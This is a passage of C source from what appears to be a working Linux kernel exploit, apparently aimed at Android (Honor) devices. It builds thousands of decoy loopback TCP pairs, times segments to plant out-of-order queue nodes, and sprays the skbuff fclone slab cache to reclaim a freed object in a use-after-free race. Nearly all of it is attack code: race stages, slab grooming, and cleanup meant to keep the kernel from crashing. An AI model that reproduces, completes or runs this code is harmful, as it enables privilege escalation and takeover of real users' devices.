	while (a->count < a->want) {
		struct pair pair = { .tx = -1, .rx = -1 };
		unsigned int l_len = 0, mss = 0;
		int err = decoy_make_pair(a->filter, listener,
					  &listen_address, a->cursor,
					  &pair, &l_len, &mss,
					  &a->filter_state);

		if (err != 0) {
			a->error = err;
			break;
		}
		a->out_pairs[a->count] = pair;
		a->out_llens[a->count] = l_len;
		if (a->l_len == 0)
			a->l_len = l_len;
		if (a->min_mss == 0 || mss < a->min_mss)
			a->min_mss = mss;
		a->count++;
	}
	close(listener);
	return NULL;
}

static unsigned int decoy_prepare(struct decoy_set *d,
				  const struct sock_filter *filter)
{
	unsigned int per_cpu = DECOY_PER_CPU_DEFAULT;
	unsigned int want = DECOY_PAIRS_DEFAULT;
	unsigned int i;
	unsigned int min_mss = 0;
	unsigned int alias_seq;
	struct decoy_port_cursor cursor;

	/* A parked decoy pool from an earlier safe miss keeps its loopback
	 * ports bound in the keeper for the lifetime of the boot.  Rotate
	 * through 127.0.0.2..127.0.0.250 (deterministic per pid/process and
	 * slot) so a subsequent run can allocate its full 6144-pair pool
	 * without a reboot; decoy counts, CPU focus and ordering are
	 * unchanged. */
	alias_seq = atomic_fetch_add_explicit(&g_decoy_alias_seq, 1U,
					      memory_order_relaxed);
	memset(&cursor, 0, sizeof(cursor));
	atomic_init(&cursor.next, DECOY_PORT_BASE);
	cursor.addr = decoy_alias_addr(alias_seq);

	decoy_init(d);
	decoy_init_cpus(d);
	if (d->ncpu <= 0)
		return 0;
	{
		const char *e = getenv("DECOY_PAIRS");

		if (e != NULL && e[0] != '\0') {
			unsigned long v = strtoul(e, NULL, 0);

			if (v >= 1UL && v <= DECOY_MAX_PAIRS)
				want = (unsigned int)v;
		}
	}
	{
		const char *e = getenv("DECOY_PER_CPU");

		if (e != NULL && e[0] != '\0') {
			unsigned long v = strtoul(e, NULL, 0);

			if (v >= 1UL && v <= 1024UL) {
				per_cpu = (unsigned int)v;
				want = per_cpu * (unsigned int)d->ncpu;
			}
		}
	}
	if (want > DECOY_MAX_PAIRS)
		want = DECOY_MAX_PAIRS;
	if (want == 0)
		return 0;
	per_cpu = (want + (unsigned int)d->ncpu - 1U) /
		(unsigned int)d->ncpu;
	d->per_cpu = per_cpu;
	d->pairs = calloc(want, sizeof(*d->pairs));
	d->failed = calloc(want, 1);
	d->llens = calloc(want, sizeof(*d->llens));
	if (d->pairs == NULL || d->failed == NULL || d->llens == NULL) {
		decoy_free_arrays(d);
		return 0;
	}
	for (i = 0; i < want; i++)
		d->pairs[i].tx = d->pairs[i].rx = -1;

	/* Create all idle pairs in parallel: each worker owns its own
	 * listener and draws sender ports from the shared atomic cursor
	 * over the dedicated decoy range.  No payload is queued here: L and
	 * B are sent only at decoy_fire() on the target CPUs, after the
	 * reclaim window, so their fclone allocations consume the stale
	 * slot. */
	{
		unsigned int nthreads = 8U;
		unsigned int port_span = DECOY_PORT_END - DECOY_PORT_BASE + 1U;
		unsigned int starts[32], ends[32], ok[32];
		struct decoy_build_arg args[32];
		pthread_t tids[32];
		struct pair *tmp_pairs;
		unsigned int *tmp_llens;
		const char *threads_env = getenv("DECOY_THREADS");

		if (threads_env != NULL && threads_env[0] != '\0') {
			unsigned long tv = strtoul(threads_env, NULL, 0);

			if (tv >= 1UL && tv <= 32UL)
				nthreads = (unsigned int)tv;
		}
		if (nthreads > want)
			nthreads = want;
		if (nthreads == 0U)
			nthreads = 1U;
		/* Bound total distinct sockets by the dedicated port range
		 * even for caller-supplied DECOY_PAIRS/DECOY_THREADS. */
		while (nthreads > 1U && want + nthreads > port_span)
			nthreads--;
		tmp_pairs = calloc(want, sizeof(*tmp_pairs));
		tmp_llens = calloc(want, sizeof(*tmp_llens));
		if (tmp_pairs == NULL || tmp_llens == NULL) {
			free(tmp_pairs);
			free(tmp_llens);
			decoy_free_arrays(d);
			return 0;
		}
		for (i = 0; i < nthreads; i++) {
			starts[i] = want * i / nthreads;
			ends[i] = want * (i + 1U) / nthreads;
			memset(&args[i], 0, sizeof(args[i]));
			args[i].filter = filter;
			args[i].out_pairs = tmp_pairs + starts[i];
			args[i].out_llens = tmp_llens + starts[i];
			args[i].want = ends[i] - starts[i];
			args[i].cursor = &cursor;
			args[i].cpu = d->cpus[i % (unsigned int)d->ncpu];
			ok[i] = pthread_create(&tids[i], NULL,
					       decoy_build_worker, &args[i]) == 0;
			if (!ok[i])
				decoy_build_worker(&args[i]);
		}
		for (i = 0; i < nthreads; i++) {
			if (ok[i])
				(void)pthread_join(tids[i], NULL);
			if (args[i].error != 0)
				fprintf(stderr,
					"DECOY_PAIR_FAIL idx=%u errno=%d\n",
					starts[i] + args[i].count,
					args[i].error > 0 ? args[i].error :
					-args[i].error);
			if (args[i].count != 0) {
				unsigned int j;

				for (j = 0; j < args[i].count; j++) {
					d->pairs[d->count] =
						tmp_pairs[starts[i] + j];
					d->llens[d->count] =
						tmp_llens[starts[i] + j];
					d->count++;
				}
				if (d->l_len == 0)
					d->l_len = args[i].l_len;
				if (min_mss == 0 ||
				    args[i].min_mss < min_mss)
					min_mss = args[i].min_mss;
			}
		}
		free(tmp_pairs);
		free(tmp_llens);
	}
	if (d->count == 0) {
		decoy_free_arrays(d);
		return 0;
	}
	d->mss = min_mss;
	fprintf(stderr,
		"DECOY_GEOM pairs=%u cpus=%d mss=%u l_len=%u ports=%u-%u\n",
		d->count, d->ncpu, d->mss, d->l_len, DECOY_PORT_BASE,
		DECOY_PORT_END);
	return d->count;
}

/* CPU-spread decoy sender for Honor app domain, where sched_setaffinity
 * is silently ignored.  Fixed per-worker pair slices guarantee every pair
 * is sent exactly once; 18 workers over the 6 app-visible CPUs give every
 * CPU ~1024 fclone allocations per phase, covering per-CPU active and
 * partial slabs without requiring affinity. */
#define DECOY_SPREAD_WORKERS 18U
struct decoy_send_arg {
	struct decoy_set *d;
	const unsigned char *data;
	atomic_uint *next;
	unsigned int id;
	unsigned int nworkers;
	unsigned int sent;
	int arm;
	int exclude_cpu;
	int cpu0;
	int cpu1;
};

static void *decoy_send_worker(void *opaque)
{
	struct decoy_send_arg *a = opaque;
	unsigned int i;

	a->cpu0 = sched_getcpu();
	if (a->arm && a->exclude_cpu >= 0) {
		/* Pinless mode: never allocate the arm-L fclone on the CPU
		 * whose active slab holds the target stale slot.  Use a
		 * shared work queue so a worker sitting on the excluded CPU
		 * consumes no pair; workers on the other CPUs arm them all. */
		for (;;) {
			unsigned int want = atomic_load_explicit(a->next,
								memory_order_relaxed);
			size_t len;

			if (want >= a->d->count)
				break;
			if (sched_getcpu() == a->exclude_cpu) {
				sched_yield();
				continue;
			}
			if (!atomic_compare_exchange_weak_explicit(
				    a->next, &want, want + 1U,
				    memory_order_relaxed,
				    memory_order_relaxed))
				continue;
			i = want;
			if (a->d->failed != NULL && a->d->failed[i])
				continue;
			len = (size_t)a->d->llens[i];
			if (send_once(a->d->pairs[i].tx, a->data, len) != 0) {
				if (a->d->failed != NULL)
					a->d->failed[i] = 1;
				continue;
			}
			a->sent++;
		}
	} else {
		for (i = a->id; i < a->d->count; i += a->nworkers) {
			size_t len;

			if (a->d->failed != NULL && a->d->failed[i])
				continue;
			len = a->arm ? (size_t)a->d->llens[i] :
				(size_t)FULL_LEAK_AUX_B_SIZE;
			if (send_once(a->d->pairs[i].tx, a->data, len) != 0) {
				if (a->d->failed != NULL)
					a->d->failed[i] = 1;
				continue;
			}
			a->sent++;
		}
	}
	a->cpu1 = sched_getcpu();
	return NULL;
}

static unsigned int decoy_send_spread(struct decoy_set *d,
				      const unsigned char *data, int arm,
				      int exclude_cpu)
{
	pthread_t tids[DECOY_SPREAD_WORKERS];
	struct decoy_send_arg args[DECOY_SPREAD_WORKERS];
	atomic_uint next;
	unsigned int cpu_counts[8] = { 0 };
	unsigned int i, sent = 0;
	int created[DECOY_SPREAD_WORKERS];

	atomic_init(&next, 0);
	memset(args, 0, sizeof(args));
	for (i = 0; i < DECOY_SPREAD_WORKERS; i++) {
		args[i].d = d;
		args[i].data = data;
		args[i].next = &next;
		args[i].id = i;
		args[i].nworkers = DECOY_SPREAD_WORKERS;
		args[i].arm = arm;
		args[i].exclude_cpu = exclude_cpu;
		created[i] = pthread_create(&tids[i], NULL,
					    decoy_send_worker, &args[i]) == 0;
		if (!created[i])
			decoy_send_worker(&args[i]);
	}
	for (i = 0; i < DECOY_SPREAD_WORKERS; i++) {
		if (created[i])
			(void)pthread_join(tids[i], NULL);
		sent += args[i].sent;
		if (args[i].cpu0 >= 0 && args[i].cpu0 < 8)
			cpu_counts[args[i].cpu0]++;
	}
	fprintf(stderr,
		"DECOY_SPREAD arm=%d workers=%u sent=%u exclude=%d cpus=%u/%u/%u/%u/%u/%u/%u/%u\n",
		arm, DECOY_SPREAD_WORKERS, sent, exclude_cpu,
		cpu_counts[0], cpu_counts[1], cpu_counts[2], cpu_counts[3],
		cpu_counts[4], cpu_counts[5], cpu_counts[6], cpu_counts[7]);
	return sent;
}

/* Phase 1 of the safe decoy: queue the gap-creating 'L' segment on every
 * decoy connection while the target stale slot is still allocated (before
 * close(q_fd)).  L must run on CPUs other than @exclude_cpu so its fclone
 * allocations never touch the excluded CPU's active slab (which holds the
 * target slot in Stage A and is being drained/reclaimed in Stage B/C).
 * The receiver's drop-'L' filter drops L, leaving the TCP sequence gap in
 * place; the retransmit timer is far from expiry (~1 s initial RTO). */
static unsigned int decoy_arm_l(struct decoy_set *d, int exclude_cpu)
{
	unsigned char *lost;
	unsigned int max_l = 0;
	unsigned int k, i;
	unsigned int allowed[DECOY_MAX_CPUS];
	unsigned int nallowed = 0;
	int orig_cpu;

	if (d == NULL || d->pairs == NULL || d->llens == NULL ||
	    d->count == 0 || d->ncpu <= 0)
		return 0;
	for (i = 0; i < d->count; i++)
		if (d->llens[i] > max_l)
			max_l = d->llens[i];
	if (max_l == 0)
		return 0;
	lost = malloc(max_l);
	if (lost == NULL)
		return 0;
	memset(lost, 'L', max_l);
	if (!affinity_effective()) {
		d->sent = decoy_send_spread(d, lost, 1, exclude_cpu);
		free(lost);
		return d->sent;
	}
	for (k = 0; k < (unsigned int)d->ncpu; k++)
		if (d->cpus[k] != exclude_cpu)
			allowed[nallowed++] = k;
	if (nallowed == 0) {
		for (k = 0; k < (unsigned int)d->ncpu; k++)
			allowed[nallowed++] = k;
	}
	orig_cpu = sched_getcpu();
	d->sent = 0;
	/* Map every pair densely across the allowed CPUs (a stride of
	 * nallowed, not ncpu) so pairs whose natural index equals the
	 * excluded CPU are still armed. */
	for (k = 0; k < nallowed; k++) {
		unsigned int ci = allowed[k];

		if (pin_current_thread(d->cpus[ci]) != 0) {
			for (i = k; i < d->count; i += nallowed)
				if (d->failed != NULL)
					d->failed[i] = 1;
			continue;
		}
		for (i = k; i < d->count; i += nallowed) {
			if (d->failed != NULL && d->failed[i])
				continue;
			if (send_once(d->pairs[i].tx, lost,
				      (size_t)d->llens[i]) != 0) {
				if (d->failed != NULL)
					d->failed[i] = 1;
				continue;
			}
			d->sent++;
		}
	}
	free(lost);
	if (orig_cpu >= 0)
		(void)pin_current_thread(orig_cpu);
	return d->sent;
}

/* Phase 2 of the safe decoy: send the 'B' segment on every decoy
 * connection.  Half of the B sends are pinned to @focus_cpu (the CPU whose
 * skbuff_fclone_cache partial lists hold the stale slot); the other half
 * are spread evenly over every CPU so a discarded stale page recycled as a
 * new fclone slab on another CPU is also consumed.  Every B send allocates
 * one fresh fclone object and parks its receive clone as a valid
 * single-node OOO rbtree root.  Called after the primary reclaim spray; if
 * the primary missed the stale fclone slot, these live B skbs fill every
 * free fclone object (including the stale one) with a valid node so the
 * subsequent connect(AF_UNSPEC) purge cannot dereference a freed SLUB
 * freelist pointer. */
static unsigned int decoy_fire_b(struct decoy_set *d, int focus_cpu)
{
	unsigned char behind[FULL_LEAK_AUX_B_SIZE];
	unsigned int k, i, j;
	unsigned int start_cpu = 0;
	unsigned int focus_n = 0;
	int orig_cpu;

	if (d == NULL || d->pairs == NULL ||
	    d->count == 0 || d->ncpu <= 0)
		return 0;
	memset(behind, 'B', sizeof(behind));
	d->sent = 0;
	d->ooo = 0;
	d->err_pairs = 0;
	d->incomplete = false;
	d->incomplete_count = 0;
	if (!affinity_effective()) {
		d->sent = decoy_send_spread(d, behind, 0, -1);
		goto wait_ooo;
	}
	orig_cpu = sched_getcpu();
	/* Each CPU can hold several frozen partial fclone slabs (the active
	 * slab plus cpu_partial_slabs), so every CPU must receive enough B
	 * allocations to drain its own per-CPU partial list.  Half the pairs
	 * stay focused on q_cpu (the stale slot's owner); the rest are split
	 * evenly across all CPUs (>128 B sends each on 6144 pairs). */
	if (focus_cpu >= 0) {
		for (k = 0; k < (unsigned int)d->ncpu; k++) {
			if (d->cpus[k] == focus_cpu) {
				start_cpu = k;
				break;
			}
		}
	}
	if (d->ncpu > 1) {
		focus_n = d->count / 2U;
		if (focus_n == 0U || focus_n > d->count)
			focus_n = d->count;
		if (pin_current_thread(focus_cpu) == 0) {
			for (i = 0; i < focus_n; i++) {
				if (d->failed != NULL && d->failed[i])
					continue;
				if (send_once(d->pairs[i].tx, behind,
					      sizeof(behind)) != 0) {
					if (d->failed != NULL)
						d->failed[i] = 1;
					continue;
				}
				d->sent++;
			}
		} else {
			focus_n = 0;
		}
	}
	for (k = 0; k < (unsigned int)d->ncpu; k++) {
		unsigned int ci = (start_cpu + k) % (unsigned int)d->ncpu;

		if (pin_current_thread(d->cpus[ci]) != 0) {
			for (i = focus_n + ci; i < d->count;
			     i += (unsigned int)d->ncpu)
				if (d->failed != NULL)
					d->failed[i] = 1;
			continue;
		}
		for (i = focus_n + ci; i < d->count;
		     i += (unsigned int)d->ncpu) {
			if (d->failed != NULL && d->failed[i])
				continue;
			if (send_once(d->pairs[i].tx, behind,
				      sizeof(behind)) != 0) {
				if (d->failed != NULL)
					d->failed[i] = 1;
				continue;
			}
			d->sent++;
		}
	}
	if (orig_cpu >= 0)
		(void)pin_current_thread(orig_cpu);
wait_ooo:
	/* Wait until every non-failed receiver reports its B skb queued in
	 * the OOO rbtree. */
	{
		uint64_t deadline = deadline_after_ms(5000U);

		for (j = 0;; j++) {
			unsigned int complete = 0;
			unsigned int total = 0;
			unsigned int failed = 0;

			for (i = 0; i < d->count; i++) {
				unsigned int n = 0;

				if (d->failed != NULL && d->failed[i]) {
					failed++;
					continue;
				}
				if (read_ooo_packets(d->pairs[i].rx, &n) ==
				    0) {
					total += n;
					if (n >= 1)
						complete++;
				}
			}
			d->ooo = total;
			d->err_pairs = failed;
			if (complete + failed >= d->count) {
				d->incomplete_count = d->count - complete -
					failed;
				d->incomplete = (d->incomplete_count != 0);
				if (failed != 0)
					d->incomplete = true;
				break;
			}
			if (monotonic_ns() >= deadline || stopping()) {
				unsigned int complete2 = 0;
				unsigned int failed2 = 0;

				for (i = 0; i < d->count; i++) {
					unsigned int n = 0;

					if (d->failed != NULL &&
					    d->failed[i]) {
						failed2++;
						continue;
					}
					if (read_ooo_packets(
						    d->pairs[i].rx, &n) == 0 &&
					    n >= 1)
						complete2++;
				}
				d->incomplete_count = d->count - complete2 -
					failed2;
				if (failed2 != 0)
					d->incomplete = true;
				if (d->incomplete_count != 0)
					d->incomplete = true;
				break;
			}
			usleep(500);
		}
	}
	return d->sent;
}


/* Upper bound on decoy pairs parked in keepers across the whole process.
 * A post-purge disposal parks only the 0-1 pair whose B skb was consumed
 * through the stale pointer, so the default leaves ample room while
 * stopping runaway parking from holding tens of thousands of descriptors
 * in the keepers. */
#define DECOY_PARKED_MAX_PAIRS_DEFAULT 65536UL
#define DECOY_PARKED_MAX_PAIRS_CEILING 262144UL
static unsigned long g_decoy_parked_pairs;

static unsigned long decoy_parked_max_pairs(void)
{
	const char *e = getenv("DECOY_PARKED_MAX_PAIRS");
	unsigned long v;

	if (e == NULL || e[0] == '\0')
		return DECOY_PARKED_MAX_PAIRS_DEFAULT;
	v = strtoul(e, NULL, 0);
	if (v < 1UL || v > DECOY_PARKED_MAX_PAIRS_CEILING) {
		fprintf(stderr,
			"DECOY_PARKED_MAX_INVALID value=%s using=%lu\n",
			e, DECOY_PARKED_MAX_PAIRS_DEFAULT);
		return DECOY_PARKED_MAX_PAIRS_DEFAULT;
	}
	return v;
}

/* Park every decoy descriptor in the keeper processes.  Used when the
 * pool is abandoned without a victim purge, or when disposal cannot
 * classify individual pairs: none of them may be closed locally. */
static void decoy_park(struct decoy_set *d)
{
	unsigned int i;
	int *fds;
	unsigned int n = 0;
	unsigned int total = 0;
	int held = 0;
	unsigned long parked_max;

	if (d == NULL || d->pairs == NULL)
		return;
	parked_max = decoy_parked_max_pairs();
	if (g_decoy_parked_pairs + d->count > parked_max) {
		fprintf(stderr,
			"DECOY_PARK_LIMIT parked=%lu add=%u max=%lu\n",
			g_decoy_parked_pairs, d->count, parked_max);
		distinct_quarantine("decoy park limit reached", false);
	}
	g_decoy_parked_pairs += d->count;
	fds = malloc(sizeof(int) * 2U * d->count);
	for (i = 0; i < d->count; i++) {
		if (d->pairs[i].tx >= 0) {
			total++;
			if (fds != NULL)
				fds[n++] = d->pairs[i].tx;
		}
		if (d->pairs[i].rx >= 0) {
			total++;
			if (fds != NULL)
				fds[n++] = d->pairs[i].rx;
		}
	}
	if (total == 0)
		held = 1;
	else if (fds != NULL)
		held = keeper_hold_fds(fds, n);
	free(fds);
	if (!held && total != 0)
		fprintf(stderr,
			"DECOY_PARK_HELD=0 pairs=%u; keeping local descriptors open\n",
			d->count);
	fprintf(stderr, "DECOY_PARK pairs=%u fds=%u held=%d kept=%u\n",
		d->count, total, held, held ? 0U : total);
	for (i = 0; i < d->count; i++) {
		if (d->pairs[i].tx >= 0 && held)
			(void)close(d->pairs[i].tx);
		if (d->pairs[i].rx >= 0 && held)
			(void)close(d->pairs[i].rx);
		d->pairs[i].tx = -1;
		d->pairs[i].rx = -1;
	}
	decoy_free_arrays(d);
	d->count = 0;
}

struct decoy_clean_arg {
	struct decoy_set *d;
	unsigned int start;
	unsigned int end;
};

static void decoy_close_clean_slice(struct decoy_set *d, unsigned int start,
				    unsigned int end)
{
	struct linger abortive = { .l_onoff = 1, .l_linger = 0 };
	unsigned int i;

	for (i = start; i < end && i < d->count; i++) {
		if (d->pairs[i].tx >= 0) {
			(void)setsockopt(d->pairs[i].tx, SOL_SOCKET,
					 SO_LINGER, &abortive,
					 sizeof(abortive));
			(void)close(d->pairs[i].tx);
		}
		if (d->pairs[i].rx >= 0) {
			(void)setsockopt(d->pairs[i].rx, SOL_SOCKET,
					 SO_LINGER, &abortive,
					 sizeof(abortive));
			(void)close(d->pairs[i].rx);
		}
		d->pairs[i].tx = -1;
		d->pairs[i].rx = -1;
	}
}

static void *decoy_close_clean_worker(void *opaque)
{
	struct decoy_clean_arg *a = opaque;

	decoy_close_clean_slice(a->d, a->start, a->end);
	return NULL;
}

/* Close the remaining intact decoy pairs after decoy_dispose_after_purge
 * has parked the hazardous ones (their pair slots are -1).  Their OOO
 * nodes are live and intact, so abortive close purges the normal OOO tree
 * safely and avoids TIME_WAIT port exhaustion across rounds.  Split the
 * 6144 pairs across 8 workers: single-threaded close was 145-269 ms right
 * before the hybrid stage. */
static void decoy_close_clean(struct decoy_set *d)
{
	unsigned int i, nt;
	struct decoy_clean_arg args[8];
	pthread_t tids[8];
	unsigned char started[8];

	if (d == NULL || d->pairs == NULL)
		return;
	nt = d->count < 8U ? d->count : 8U;
	for (i = 0; i < nt; i++) {
		args[i].d = d;
		args[i].start = d->count * i / nt;
		args[i].end = d->count * (i + 1U) / nt;
		started[i] = pthread_create(&tids[i], NULL,
					    decoy_close_clean_worker,
					    &args[i]) == 0;
		if (!started[i])
			decoy_close_clean_worker(&args[i]);
	}
	for (i = 0; i < nt; i++)
		if (started[i])
			(void)pthread_join(tids[i], NULL);
	decoy_free_arrays(d);
	d->count = 0;
}

/* Disposal after a victim purge that may have consumed one decoy B skb.
 * Intact decoy rx sockets still hold their B skb (rmem > 0, ~1088 B).
 * The pair whose B was freed through the stale pointer reports rmem == 0
 * while its OOO queue still counts the queued B (the tree points at the
 * freed node).  A pair whose B was never queued (send failed/unsent)
 * reports rmem == 0 and ooo == 0, so it has no dangling node and can be
 * closed.  Park only hazardous pairs (both tx and rx: closing tx could
 * reset and purge the dangling rx) and abortively close every intact pair. */
static bool decoy_pair_hazard_after_purge(struct decoy_set *d,
					  unsigned int i)
{
	int rx = d->pairs[i].rx;
	unsigned int rmem = 0, backlog = 0, ooo = 0;

	if (rx < 0)
		return true;
	if (read_socket_meminfo(rx, &rmem, &backlog) != 0)
		return true;
	if (rmem != 0U)
		return false;
	if (read_ooo_packets(rx, &ooo) != 0)
		return true;
	return ooo != 0U;
}

static void decoy_dispose_after_purge(struct decoy_set *d)
{
	unsigned int i;
	unsigned int count;
	unsigned int closed = 0;
	int *haz;
	size_t n = 0;
	unsigned long nhaz = 0;
	unsigned long parked_max;
	int held = 0;

	if (d == NULL || d->pairs == NULL || d->count == 0)
		return;
	count = d->count;
	haz = malloc(sizeof(int) * 2U * count);
	if (haz == NULL) {
		fprintf(stderr,
			"DECOY_HAZ_ALLOC_FAIL pairs=%u; parking entire pool\n",
			count);
		decoy_park(d);
		return;
	}
	for (i = 0; i < count; i++) {
		int tx = d->pairs[i].tx;
		int rx = d->pairs[i].rx;

		if (tx < 0 && rx < 0)
			continue;
		if (!decoy_pair_hazard_after_purge(d, i)) {
			closed++;
			continue;
		}
		if (tx >= 0)
			haz[n++] = tx;
		if (rx >= 0)
			haz[n++] = rx;
		nhaz++;
		d->pairs[i].tx = -1;
		d->pairs[i].rx = -1;
	}
	if (nhaz != 0) {
		parked_max = decoy_parked_max_pairs();
		if (g_decoy_parked_pairs + nhaz > parked_max) {
			fprintf(stderr,
				"DECOY_PARK_LIMIT parked=%lu add=%lu max=%lu\n",
				g_decoy_parked_pairs, nhaz, parked_max);
			distinct_quarantine(
				"decoy hazard park limit reached", false);
		}
		g_decoy_parked_pairs += nhaz;
		held = n != 0 ? keeper_hold_fds(haz, (unsigned int)n) : 1;
		if (held) {
			for (i = 0; i < n; i++)
				(void)close(haz[i]);
		} else if (n != 0) {
			fprintf(stderr,
				"DECOY_HAZ_PARK_HELD=0 pairs=%lu; keeping local descriptors open\n",
				nhaz);
		}
	}
	free(haz);
	fprintf(stderr,
		"DECOY_HAZ_PARK pairs=%lu fds=%zu intact_closed=%u held=%d kept=%zu\n",
		nhaz, n, closed, nhaz == 0 ? 1 : held,
		(n != 0 && !held) ? n : (size_t)0);
	if (closed != 0)
		decoy_close_clean(d);
	else {
		decoy_free_arrays(d);
		d->count = 0;
	}
}

/* Close a decoy pool that was prepared but never fired (race did not
 * produce a hazardous victim, or the pre-purge gate missed).  Its B
 * packets were never sent, so no OOO tree references any skb and closing
 * the normal TCP pairs is safe. */
static void decoy_discard(struct decoy_set *d)
{
	unsigned int i;

	if (d == NULL || d->pairs == NULL)
		return;
	{
		struct linger abortive = { .l_onoff = 1, .l_linger = 0 };

		for (i = 0; i < d->count; i++) {
			if (d->pairs[i].tx >= 0) {
				(void)setsockopt(d->pairs[i].tx, SOL_SOCKET,
						 SO_LINGER, &abortive,
						 sizeof(abortive));
				(void)close(d->pairs[i].tx);
			}
			if (d->pairs[i].rx >= 0) {
				(void)setsockopt(d->pairs[i].rx, SOL_SOCKET,
						 SO_LINGER, &abortive,
						 sizeof(abortive));
				(void)close(d->pairs[i].rx);
			}
			d->pairs[i].tx = -1;
			d->pairs[i].rx = -1;
		}
	}
	decoy_free_arrays(d);
	d->count = 0;
}

struct full_socket_pair {
	int tx;
	int rx;
};

struct q_close_b_group;

struct full_leak_stage {
	struct pair aux;
	struct decoy_set decoys;
	struct distinct_aux_arg aux_argument;
	struct distinct_race_result race;
	pthread_t aux_thread;
	int (*pipes)[2];
	unsigned int pipes_made;
	unsigned int pipes_resized;
	unsigned int pipes_filled;
	unsigned int pipes_retired;
	bool aux_started;
	bool aux_joined;
	bool gate;
	bool candidate_valid;
	struct q_close_b_group *q_group;
	pid_t q_worker_tid;
	uint32_t aux_tx_idle_wmem;
};

struct full_exploit_stage {
	struct decoy_set decoys;
	struct full_socket_pair *guards;
	struct full_socket_pair *flush_guards;
	struct distinct_race_result race;
	int listener;
	unsigned int pairs_made;
	unsigned int flush_made;
	bool pre_armed;
	bool flush_armed;
	bool gate;
	bool post_armed;
	bool q_freed;
	bool guards_drained;
	bool sprayed;
	bool stale_purged;
};

_Static_assert(FULL_PRE_GUARD_COUNT < FULL_GUARD_COUNT,
	       "pre-guard split must leave tail guards");
_Static_assert(FULL_LEAK_MAX_STAGES + FULL_FINAL_MAX_STAGES ==
	       DISTINCT_FULL_PORT_SLOTS,
	       "leak and final stages must own disjoint port slots");
_Static_assert(FULL_GATE_ATTEMPTS_PER_STAGE <= DISTINCT_MAX_ATTEMPTS,
	       "per-stage gate attempts must fit retained-round storage");
_Static_assert(FULL_FIRST_DRAIN_COUNT < FULL_GUARD_COUNT,
	       "first drain must leave a second drain");
_Static_assert(FULL_FIRST_DRAIN_COUNT +
	       FULL_RECLAIM_CPU_COUNT * FULL_RECLAIM_GUARDS_PER_CPU ==
	       FULL_PRE_GUARD_COUNT,
	       "pre-guard tail must cover all reclaim CPUs");
_Static_assert(FULL_REMOTE_KICK_GUARDS_PER_CPU +
	       FULL_LOCAL_TAIL_GUARDS_PER_CPU ==
	       FULL_RECLAIM_GUARDS_PER_CPU,
	       "remote kick and local tail must cover each CPU reservation");
_Static_assert(FULL_LEAK_MAX_STAGES + FULL_FINAL_MAX_STAGES ==
	       DISTINCT_FULL_PORT_SLOTS,
	       "leak and final port slots must stay disjoint");

static void full_init_race_result(struct distinct_race_result *race)
{
	memset(race, 0, sizeof(*race));
	race->victim_fd = -1;
	race->q_fd = -1;
	race->old_fd = -1;
}

static void full_init_leak_stage(struct full_leak_stage *stage)
{
	memset(stage, 0, sizeof(*stage));
	decoy_init(&stage->decoys);
	stage->aux.tx = -1;
	stage->aux.rx = -1;
	full_init_race_result(&stage->race);
	atomic_init(&stage->aux_argument.ready, 0);
	atomic_init(&stage->aux_argument.l_done, 0);
	atomic_init(&stage->aux_argument.phase, 0);
	atomic_init(&stage->aux_argument.b_done, 0);
	atomic_init(&stage->aux_argument.release, 0);
	atomic_init(&stage->aux_argument.error, 0);
	atomic_init(&stage->aux_argument.q_closed, 0);
	atomic_init(&stage->aux_argument.q_worker_done, 0);
	atomic_init(&stage->aux_argument.delegate_b, 0);
	stage->aux_argument.b_cpu = -1;
	stage->aux_argument.tid = 0;
	stage->aux_argument.close_fd = -1;
	stage->aux_argument.pair = &stage->aux;
	stage->aux_argument.decoys = NULL;
}

static void full_init_exploit_stage(struct full_exploit_stage *stage)
{
	memset(stage, 0, sizeof(*stage));
	decoy_init(&stage->decoys);
	stage->listener = -1;
	full_init_race_result(&stage->race);
}

/* A decoy pool only armed/fired after a successful race root; if
 * distinct_run_dual_race() fails all rounds the pool is still pristine and
 * can be moved to the next leak stage instead of spending ~2 s rebuilding
 * 6144 pairs.  All post-root exit paths keep their park/close-clean logic. */
static struct decoy_set g_stage_a_decoy_cache;
static bool g_stage_a_decoy_cached;

static uint16_t full_stage_port_offset(bool final_stage, unsigned int index)
{
	unsigned int slot = final_stage ? index + FULL_LEAK_MAX_STAGES : index;

	return (uint16_t)(slot * 32U);
}

static void *full_leak_aux_thread(void *opaque)
{
	struct distinct_aux_arg *argument = opaque;
	unsigned char lost[FULL_LEAK_LOST_SIZE];
	unsigned char behind[FULL_LEAK_AUX_B_SIZE];
	unsigned char byte;
	int error_number;
	int phase;

	(void)pthread_setname_np(pthread_self(), "full-leak-aux");
	argument->tid = (pid_t)syscall(SYS_gettid);
	/* Keep L and B on the reclaim CPU: L arms the retransmit timer
	 * whose ACK later frees the order-3 frag page; the freed page must
	 * land on this CPU's PCP list for the pipe-ring slabs to reuse it. */
	error_number = pin_current_thread(argument->cpu);
	if (error_number != 0)
		goto preparation_failure;
	memset(lost, 'L', sizeof(lost));
	memset(behind, 'B', sizeof(behind));
	atomic_store_explicit(&argument->ready, 1, memory_order_release);
	/* Wait for phase 1: main has the root socket and is almost ready to
	 * free the stale fclone object. Send L now so that its fclone skb is
	 * allocated before the target object is released, and while the
	 * sender's initial cwnd still carries both L and the later B segment
	 * (sending L too early lets the RTO/cwnd stall B behind the dropped
	 * L segment). */
	for (;;) {
		phase = atomic_load_explicit(&argument->phase,
					     memory_order_acquire);
		if (phase != 0)
			break;
		if (stopping()) {
			error_number = ETIMEDOUT;
			goto preparation_failure;
		}
		(void)distinct_futex_wait(&argument->phase, 0);
	}
	if (phase < 0) {
		/* Retired before sending: leave l_done/b_done clear so the
		 * delegated Q-worker completion is not mistaken for aux
		 * completion. */
		return NULL;
	}
	if (argument->b_cpu >= 0)
		(void)pin_current_thread(argument->b_cpu);
	error_number = send_once(argument->pair->tx, lost, sizeof(lost));
	if (error_number != 0) {
		atomic_store_explicit(&argument->error, error_number,
				      memory_order_release);
		atomic_store_explicit(&argument->l_done, 1,
				      memory_order_release);
		atomic_store_explicit(&argument->b_done, 1,
				      memory_order_release);
		return NULL;
	}
	atomic_store_explicit(&argument->l_done, 1, memory_order_release);
	/* Wait for phase 2: main has freed the stale fclone object. */
	for (;;) {
		phase = atomic_load_explicit(&argument->phase,
					     memory_order_acquire);
		if (phase >= 2)
			break;
		if (phase < 0) {
			atomic_store_explicit(&argument->b_done, 1,
					      memory_order_release);
			return NULL;
		}
		if (stopping()) {
			error_number = ETIMEDOUT;
			goto preparation_failure;
		}
		(void)distinct_futex_wait(&argument->phase, 1);
	}
	if (atomic_load_explicit(&argument->delegate_b, memory_order_acquire)) {
		while (atomic_load_explicit(&argument->release,
					    memory_order_acquire) == 0)
			(void)distinct_futex_wait(&argument->release, 0);
